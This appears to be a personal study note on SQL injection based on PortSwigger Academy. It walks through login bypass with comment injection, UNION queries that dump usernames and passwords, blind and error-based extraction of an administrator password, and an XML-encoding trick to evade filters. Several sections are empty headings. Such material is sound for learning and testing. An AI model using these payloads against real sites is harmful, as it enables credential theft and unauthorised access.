---
aliases:
  - SQLi
draft: false
tags:
  - vulnerabilities
  - SQL
  - SQLi
  - Pothole
---
## SQLi Definition
As the name implies, SQL injection is a vulnerability where attackers can ==manipulate the query== the application makes to the database (which is in the SQL language).
## SQLi Impact
- Access and manipulate sensitive database data.
- Escalate into compromising underlying server or other back-end infrastructure.
- Enable Denial-of-Service attacks.
- Persistent backdoor into an organisation's systems for long-term compromise.
## Detecting SQLi Vulnerabilities
Manually, you can use a systematic set of tests against *every* entry point in the app:
- The single-quote character `'`, look for errors.
- Some SQL-specific syntax, one that evaluates to the **base (original) value** of the entry point, and another to a **different value**, look for any difference in response.
- Boolean condition such as `OR 1=1` and `OR 1=2` and once again look for difference.
- Payloads designed to trigger **time delays** when executed within a SQL query, see if it takes longer.
- OAST payloads designed to trigger an out-of-band network interaction when executed within a SQL query.
## SQLi Vulns in Different Parts of the Query
Most SQLi vulns occur at the `WHERE` clause of a `SELECT` query. 

That being said, they can still occur at **any location** in the query, and with different query types. Some other common ones are:
- `UPDATE` statements, within the updated values or the `WHERE` clause.
- `INSERT` statements, within the inserted values.
- `SELECT` statements, within the table or column name.
- `SELECT` statements, within the `ORDER BY` clause.
## SQLi Examples
### Retrieving Hidden Data
Imagine a shopping app that displays products in different categories. When the user clicks on the **Gifts** category, the browser requests the URL:
``` 
https://insecure-website.com/products?category=Gifts
```
Which the app then translates to an SQL query. 
``` SQL
SELECT * FROM products WHERE category = 'Gifts' AND released = 1
```
This query essentially returns:
- All details
- From the `PRODUCT` table
- But only if the `category` is `Gifts` and `released` is `1`.

This means that products that don't belong to `Gifts` or have `released=0` are hidden from us. 

We can change this by adding `'--` after `Gifts` to our request.

``` 
https://insecure-website.com/products?category=Gifts'--
```
Translates to:
``` SQL
SELECT * FROM products WHERE category = 'Gifts'--' AND released = 1
```
Note that `--` is a **comment** indicator, meaning the original query about only including released products gets skipped completely, so now all products under Gifts are displayed.

A similar attack that includes all products **regardless of categories** is:
``` SQL
SELECT * FROM products WHERE category = 'Gifts' OR 1=1--' AND released = 1
```
Because 1=1 is always true, the statement will always be true no matter the category, effectively becoming `SELECT * FROM products`, returning all items.

>[!Warning] Be Careful with OR 1=1
>Take care when injecting the condition `OR 1=1` into a SQL query. Even if it appears to be harmless in context, it's common for applications to use data from a single request in **multiple different queries**.
>
>If your condition reaches an `UPDATE` or `DELETE` statement, for example, it can result in an accidental loss of data.
### Subverting Application Logic
Imagene that an app checks for valid logins by submitting an SQL query like the following:
``` SQL
SELECT * FROM users WHERE username = 'wiener' AND password = 'bluecheese'
```
~~you won't believe me but wiener is the actual example~~

If the SQL query is successful, then the user is logged in successfully.

What an attacker can do here is **login as any user** without needing a password. By adding a `'--` after the username of the account we want to hijack, we remove the password requirement. Like the following query:
``` SQL
SELECT * FROM users WHERE username = 'wiener'--' AND password = 'bluecheese'
```
Tada, you're now logged in as wiener without having wiener's password. (Let's be real it was probably `yomom123` anyway).
## UNION Attacks
In cases where the application shows you the results of the SQL query, the attacker can use the keyword `UNION` to **append additional results** to the original query.

>[!Example]+ Basic UNION Attack
>For a basic example, let's say the user inputs `Gifts`, resulting in:
> ``` SQL
> SELECT name, description FROM products WHERE category = 'Gifts'
> ```
> An attacker can change their input to `Gifts' UNION SELECT username, password FROM users--`, which translates to:
> ``` SQL
> SELECT name, description FROM products WHERE category = 'Gifts' UNION SELECT username, password FROM users--
> ```
> The first result is the original Gift products, but the 2nd will give us the username and passwords of all accounts. 

But before you can carry out these attacks you must first meet two requirements:
1. The new query must return the same **number of columns** as the old one.
2. The **data types** in each column must be compatible with the output of the new query.

Remember, we're viewing the results through the website, so the HTML acts as a container for the output of the query. If we try to put things the container can't fit or it wasn't meant for, naturally an error occurs.

So *before* we actually carry out the attack, we usually find out:
1. [[#Determine the Number of Columns|How many columns]] the original query returns.
2. [[#Determine the Data Type|What are the data type]] each column is using.
### Determine the Number of Columns
#### ORDER BY
The first method we can use is to inject a series of `ORDER BY` commands, incrementing the column number each time until an error occurs. 

```
' ORDER BY 1--
' ORDER BY 2--
' ORDER BY 3--
...
```

This modifies the query so it orders the results differently, but we don't care about that. The **very last number before the error** would be the the actual column number. After all, if there are only 2 columns, `' ORDER BY 3--` makes no sense.

>[!info]+ The Error Message
>```
>The ORDER BY position number 3 is out of range of the number of items in the select list.
>```
>The application might return this as well, but more often that not it'll just give you a generic error response, or return no results at all. As long as you see a visible difference in response, you can infer the number of columns.
#### SELECT NULL
The 2nd method is by spamming `UNION SELECT NULL--` until we stop getting an error.
``` 
' UNION SELECT NULL--
' UNION SELECT NULL, NULL--
' UNION SELECT NULL, NULL, NULL--
...
```
This works because if the number on of nulls **don't exactly match** the number of columns, we get an error. We use `NULL` because it's compatible regardless of what data type the column returns.

The error message it should return (which we may or may not see):
``` 
All queries combined using a UNION, INTERSECT or EXCEPT operator must have an equal number.
```

>[!Warning]+ This Method Can Fail
>When the number of nulls matches the number of columns, the database returns an additional row in the result set, containing null values in each column, and this can **affect the HTTP response** depending on the application code.
>
>If you're lucky, you'll see some additional content in the reponse, like an extra row on the HTML table. Otherwise the null values might trigger a different error, like `NullPointerException`.
>
>In the worst case, it looks ==identical== to a response caused by the wrong number of nulls, rendering this ineffective.

>[!Note]+ Database-Specific Syntax
>Recall that on *Oracle*, every `SELECT` query must have the `FROM` keyword and a valid table, which we can use the built-in table `dual`.
>So the payload would look like this instead:
>```
>' UNION SELECT NULL FROM dual--
>```
>Meanwhile, on *MySQL*, the comments need to have a space after the `--` or it fails.
### Determine the Data Type
After determining the number of required columns, you can probe each one and test if it holds the data type you want. We do this by submitting a series of `UNION SELECT` payloads that place a *string* value into each column.
```
' UNION SELECT 'a', NULL, NULL--
' UNION SELECT NULL, 'a', NULL--
' UNION SELECT NULL, NULL, 'a'--
```
If compatible, you'll see the response contain the injected string value (which in the example is `a`).

If incompatible, you'll see an error, possibly with the message: 
```
Conversion failed when converting the varchar value 'a' to data type int.
```
### Retrieving Interesting Data
So once we've got the number of columns and their data types, we can get to the fun stuff. Assume that:
- Original query returns two columns that both return string.
- Injection point is a quoted string within the `WHERE` clause.
- Database has a table called `users` with columns `username` and `password`.

We can retrieve the username and passwords with payload:
```
' UNION SELECT username, password FROM users--
```
>[!info] Knowing the Table Name and Columns
>Of course, in a real scenario you probably wouldn't know what the table is called. There are ways to find out these kinds of structures, which we get into in [[#Examining the Database]].
### Retrieving Multiple Values In a Single Column
Let's say you only have one column that returns string, but you want to get the info from two or more columns. You could retrieve them one by one, but a different, simpler way is to **concatenate** the results together into one column using the `||` operator.
``` 
' UNION SELECT username || '~' || password FROM users--
```
This returns the username and passwords separated by `~`, like so:
``` 
administrator~s3cure
wiener~peter
carlos~montoya
```
>[!Warning] Database Syntax
>The database syntax for concatenation differs based on the type, refer to [[#SQLI Database Type Cheatsheet]].

## Examining the Database
It's generally necessary to find out details about the database.
- **Type & Version**
  Different database types have different syntax.
- **Database Contents**
  Knowing all the table or column names helps identify where the data we want is stored and carry out certain commands.
### Type & Version
We can inject provider-specific queries to see if one sticks.

| Database Type    | Query                     |
| ---------------- | ------------------------- |
| Microsoft, MySQL | `SELECT @@version`        |
| Oracle           | `SELECT * FROM v$version` |
| PostgreSQL       | `SELECT version()`        |
>[!Example]- Oracle Example
>``` 
>'UNION SELECT @@version--
>```
>Which returns something like this if successful:
>``` 
>Microsoft SQL Server 2016 (SP2) (KB4052908) - 13.0.5026.0 (X64) 
>Mar 18 2018 09:11:49 
>Copyright (c) Microsoft Corporation 
>Standard Edition (64-bit) on Windows Server 2016 Standard 10.0 <X64> (Build 14393: ) (Hypervisor)
>```
### Database Contents
Most database types (except *Oracle* because it wants to be special) have a set of views called the information schema with info about the database.

>[!Warning] Database Syntax
>Once again, the command for displaying this looks different based on the database type, refer to [[#SQLI Database Type Cheatsheet]].

>[!Example]+
>```
>SELECT * FROM information_schema.tables
>```
>Returns the output indicating 3 tables:
>```
>TABLE_CATALOG TABLE_SCHEMA TABLE_NAME TABLE_TYPE ===================================================== 
>MyDatabase           dbo                    Products        BASE TABLE 
>MyDatabase           dbo                    Users               BASE TABLE 
>MyDatabase           dbo                    Feedback      BASE TABLE
>```
>``` 
>SELECT * FROM information_schema.columns WHERE table_name = 'Users'
>```
>Returns the output indicating 3 columns:
>``` 
>TABLE_CATALOG TABLE_SCHEMA TABLE_NAME COLUMN_NAME DATA_TYPE ============================================================ MyDatabase            dbo                     Users                  UserId                int 
>MyDatabase            dbo                     Users                Username       varchar 
>MyDatabase            dbo                     Users                 Password        varchar
>```
## Blind SQLi
Many instances of SQL injection are blind, which means that we **don't see the results** of the query or the details of any database errors. This makes injection a bit more **difficult**, since techniques like [[#UNION Attacks]] are no longer effective. 
### Conditional Responses
Consider an application that uses tracking cookies to gather analytics about usage. Request to the app include a cookier header like this:
``` 
Cookie: TrackingId=u5YD3PapBcR4lN3e7Tj4
```
The app uses the cookie as part of an SQL query to see see if this is a known user:
``` 
SELECT TrackingId FROM TrackedUsers WHERE TrackingId = 'u5YD3PapBcR4lN3e7Tj4'
```
If the tracking id is recognised, the app displays a "Welcome back!" response, otherwise no message is displayed. This query is vulnerable to sqli, but we won't see any results from the query, so it's blind. 

However, because we can see a **different behaviour** (whether there's a welcome message) based on whether the query is successful, we can ==determine the answer to any single injected condition==, and extract data one piece at a time.

To illustrate this, I modify the cookie with two conditions:
``` 
…xyz' AND '1'='1
…xyz' AND '1'='2
```
The first one returns results ("Welcome back!") since `1=1` is true.
The second then fails, and no welcome back message is displayed.

Well, if I changed `1=1` to something like `(SELECT password FROM users WHERE username = 'adminstrator') = 'password'`, and it returns the welcome back message, I immediately know that the password for admin is password.

Of course, that was a lucky guess, but if I break it down using `SUBSTRING` to ==systematically true-false each character==, then suddenly it's a lot more feasible.
``` 
xyz' AND SUBSTRING((SELECT Password FROM Users WHERE Username = 'Administrator'), 1, 1) > 'm
```
This query selects the first character from the password for the administrator, and compared it's ASCII number with m. If it's true, it's larger than t, so we follow it up with:
``` 
xyz' AND SUBSTRING((SELECT Password FROM Users WHERE Username = 'Administrator'), 1, 1) > 't
```
If we don't receive a message, we know it's less than t, and try the characters in between m and t, eventually sending:
``` 
`xyz' AND SUBSTRING((SELECT Password FROM Users WHERE Username = 'Administrator'), 1, 1) = 's`
```
>[!Tip] Burpsuite Intruder
>This is incredibly tedious to do by hand so you can use intruder to send mass payloads.

> [!Info]- SQL `SUBSTRING` Format
> `SUBSTRING (string, start, length)`
> 1. `string` is the selected string, we can use a subquery to select a string from a table.
> 2. `start` is the start position, first character in string is 1.
> 3. `length` is the number of characters to extract.

>[!Warning] Database Syntax
>Some use `SUBSTR` instead, see [[#SQLI Database Type Cheatsheet]].
### Error-based SQLi
We use **error messages** to either extract or infer sensitive data from the database, even in blind.
#### Trigger Specified Error
Edit the tracking cookie:
``` 
xyz' AND (SELECT CASE WHEN (1=2) THEN 1/0 ELSE 'a' END)='a 
xyz' AND (SELECT CASE WHEN (1=1) THEN 1/0 ELSE 'a' END)='a
```
First result evaluates to `'a'` which is fine.
Second result evaluates to `1/0` which causes a divide-by-zero error.

If the second result's error causes a difference in HTTP response, then ==error = injected condition true==, which we can exploit the same way as [[#Conditional Responses]].

``` 
xyz' AND (SELECT CASE WHEN (Username = 'Administrator' AND SUBSTRING(Password, 1, 1) > 'm') THEN 1/0 ELSE 'a' END FROM Users)='a
```
>[!Info] SQL Case Format
>Case essentially is an if-else statement.
>Syntax: `CASE WHEN condition1 THEN result1 ELSE default_result`
#### Error Output Data
A database misconfiguration can result in verbose error messages.
For example:
``` 
Unterminated string literal started at position 52 in SQL SELECT * FROM tracking WHERE id = '''. Expected char
```
This straight up **shows us the whole query**! That's basically turning blind sql into a visible one! 

We can also use `CAST ()` function, which converts one data type to another.
``` 
CAST ((SELECT example_column FROM example_table) AS int)
```
Since the data type is incompatible, it may cause an error like:
``` 
ERROR: invalid input syntax for type integer: "Example data"
```
This can be useful if a **character limit** prevents you from triggering [[#Conditional Responses]].
### Time Delays
## Second Order SQLi

| First Order SQLi                                                                                                    | Second Order SQLi                                                                                           |
| ------------------------------------------------------------------------------------------------------------------- | ----------------------------------------------------------------------------------------------------------- |
| Application processes user input from an HTTP request and incorporates the input into a SQL query in an unsafe way. | aka *stored SQL injection*, application takes user input from an HTTP request and stores it for future use. |

Second Order SQLi is usually done by placing the input into into a database, but no vulnerability has occured yet. It's only later, when handling a **different HTTP request**, that the application retrieves & uses the stored data for a SQL query in an unsafe way.

It often occurs in situations where developers are aware of SQL injection vulnerabilities, but only safely handle the *initial* placement of the input into the database. 

Because all data within the database is implicitly trusted, there's no check when processing internal data, so the data gets handled unsafely.
## SQLi in Different Contexts
While we commonly see the query being used to inject malicious SQL payload, SQL injection attacks can be delivered using **any controllable input** that is processed as a SQL query by the application. For example, some websites take input in *JSON* or *XML* format and use this to query the database.

Different formats may provide different ways for you to **obfuscate attacks** that are otherwise blocked due to WAFs and other defense mechanisms. Weak implementations often only look for common SQL injection keywords within the request, so we might bypass these filters by **encoding or escaping characters** of the prohibited keywords. For example, the following XML-based SQL injection uses an XML escape sequence to encode the `S` character in `SELECT`:

``` 
<stockCheck> <productId>123</productId> <storeId>999 &#x53;ELECT * FROM information_schema.tables</storeId> </stockCheck>
```

This will be decoded server-side before being passed to the SQL interpreter as:
``` SQL
SELECT * FROM information_schema.tables
```

For detailed methods, see [[Attack Obfuscation using Encodings]].
## SQLI Database Type Cheatsheet
## SQLi Prevention
# References
[Portswigger Academy SQL Injection](https://portswigger.net/web-security/sql-injection)